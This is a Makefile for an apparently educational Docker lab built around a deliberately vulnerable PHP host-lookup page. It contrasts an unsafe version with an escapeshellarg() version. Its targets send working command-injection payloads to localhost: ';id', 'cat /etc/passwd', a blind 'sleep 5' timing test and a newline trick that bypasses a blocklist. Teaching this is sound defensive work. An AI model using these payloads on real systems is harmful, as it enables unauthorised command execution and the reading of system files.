SHELL := /bin/bash
COMPOSE ?= docker compose
BASE ?= http://127.0.0.1:8084

.DEFAULT_GOAL := help

.PHONY: help up down reset logs ps shell normal id hostname passwd blind safe filtered test

help: ## Show this help
	@grep -E '^[a-zA-Z0-9_-]+:.*?## ' $(MAKEFILE_LIST) | awk 'BEGIN {FS = ":.*?## "}; {printf "  %-12s %s\n", $$1, $$2}'

up: ## Build and start the vulnerable app
	$(COMPOSE) up -d --build

down: ## Stop and remove the container
	$(COMPOSE) down

reset: down up ## Recreate the container

logs: ## Follow Apache logs
	$(COMPOSE) logs -f

ps: ## Show container status
	$(COMPOSE) ps

shell: ## Open a shell in the container
	$(COMPOSE) exec web bash

normal: ## Normal host lookup
	curl -s "$(BASE)/lookup.php?host=127.0.0.1"

id: ## Inject `id`
	curl -s "$(BASE)/lookup.php?host=127.0.0.1%3Bid"

hostname: ## Inject `hostname` (proves the container)
	curl -s "$(BASE)/lookup.php?host=127.0.0.1%3Bhostname"

passwd: ## Inject `cat /etc/passwd`
	curl -s "$(BASE)/lookup.php?host=127.0.0.1%3Bcat%20%2Fetc%2Fpasswd"

blind: ## Time-based detection with `sleep 5`
	@echo "Timing a 5-second blind injection..."
	@time curl -s -o /dev/null "$(BASE)/lookup.php?host=127.0.0.1%3Bsleep%205"

safe: ## Same payload against the escapeshellarg() version
	curl -s "$(BASE)/safe.php?host=127.0.0.1%3Bid"

filtered: ## Bypass the blocklist with a newline
	curl -s "$(BASE)/filtered.php?host=127.0.0.1%0Aid"

test: ## Run the whole demo sequence
	@echo '=== normal ==='; $(MAKE) normal
	@echo; echo '=== id ==='; $(MAKE) id
	@echo; echo '=== hostname ==='; $(MAKE) hostname
	@echo; echo '=== passwd ==='; $(MAKE) passwd
	@echo; echo '=== blind ==='; $(MAKE) blind
	@echo; echo '=== safe ==='; $(MAKE) safe
	@echo; echo '=== filter bypass ==='; $(MAKE) filtered
